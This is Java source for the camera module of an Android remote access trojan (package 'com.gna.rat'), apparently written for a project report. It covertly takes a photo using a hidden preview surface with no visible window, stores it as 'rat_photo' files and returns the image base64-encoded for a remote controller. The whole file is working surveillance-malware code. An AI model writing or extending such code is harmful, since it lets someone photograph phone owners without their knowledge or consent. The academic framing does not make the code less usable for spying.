package com.gna.rat;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.hardware.Camera;
import android.os.Environment;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

/**
 * Camera module (report Table 3.3, capture_photo).
 *
 * Uses the legacy Camera API, which is what the report describes and what
 * works from a foreground service holding the CAMERA permission.
 *
 * The JPEG is written to external storage and returned base64 encoded.
 */
public final class CameraModule {

    private CameraModule() {
    }

    public static JSONObject capture(Context ctx, int cameraId) {
        JSONObject out = new JSONObject();
        Camera cam = null;
        try {
            int count = Camera.getNumberOfCameras();
            if (count == 0) {
                Json.put(out, "error", "no camera on this device");
                return out;
            }
            int id = (cameraId < 0 || cameraId >= count) ? 0 : cameraId;

            cam = Camera.open(id);
            Camera.Parameters params = cam.getParameters();

            // Smallest sane resolution keeps the returned payload manageable.
            List<Camera.Size> sizes = params.getSupportedPictureSizes();
            if (sizes != null && !sizes.isEmpty()) {
                Camera.Size smallest = sizes.get(0);
                for (Camera.Size s : sizes) {
                    if (s.width * s.height < smallest.width * smallest.height) {
                        smallest = s;
                    }
                }
                params.setPictureSize(smallest.width, smallest.height);
            }
            cam.setParameters(params);

            // A preview surface is required before a still capture on most
            // devices. A throwaway SurfaceTexture satisfies that without
            // needing a window or a layout.
            android.graphics.SurfaceTexture texture =
                    new android.graphics.SurfaceTexture(0);
            cam.setPreviewTexture(texture);
            cam.startPreview();

            final CountDownLatch latch = new CountDownLatch(1);
            final Bitmap[] taken = new Bitmap[1];

            cam.takePicture(null, null, new Camera.PictureCallback() {
                @Override
                public void onPictureTaken(byte[] data, Camera c) {
                    try {
                        taken[0] = BitmapFactory.decodeByteArray(data, 0,
                                data.length);
                    } catch (Throwable ignored) {
                    }
                    latch.countDown();
                }
            });

            latch.await(20, TimeUnit.SECONDS);
            cam.stopPreview();

            Bitmap bmp = taken[0];
            if (bmp == null) {
                Json.put(out, "error", "camera returned no image");
                return out;
            }

            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 80, bos);
            byte[] jpeg = bos.toByteArray();
            bmp.recycle();

            File dir = Environment.getExternalStoragePublicDirectory(
                    Environment.DIRECTORY_PICTURES);
            if (dir == null) {
                dir = ctx.getExternalFilesDir(null);
            }
            if (dir == null) {
                dir = ctx.getFilesDir();
            }
            if (dir != null && !dir.exists() && !dir.mkdirs()) {
                Json.put(out, "error", "cannot create output directory");
                return out;
            }
            File outFile = new File(dir,
                    "rat_photo_" + System.currentTimeMillis() + ".jpg");
            try (FileOutputStream fos = new FileOutputStream(outFile)) {
                fos.write(jpeg);
            }

            Json.put(out, "path", outFile.getAbsolutePath());
            Json.put(out, "camera_id", id);
            Json.put(out, "size", jpeg.length);
            Json.put(out, "format", "jpeg");
            Json.put(out, "base64", android.util.Base64.encodeToString(jpeg,
                    android.util.Base64.NO_WRAP));
        } catch (Throwable t) {
            Json.put(out, "error", String.valueOf(t.getMessage()));
        } finally {
            if (cam != null) {
                try {
                    cam.release();
                } catch (Throwable ignored) {
                }
            }
        }
        return out;
    }
}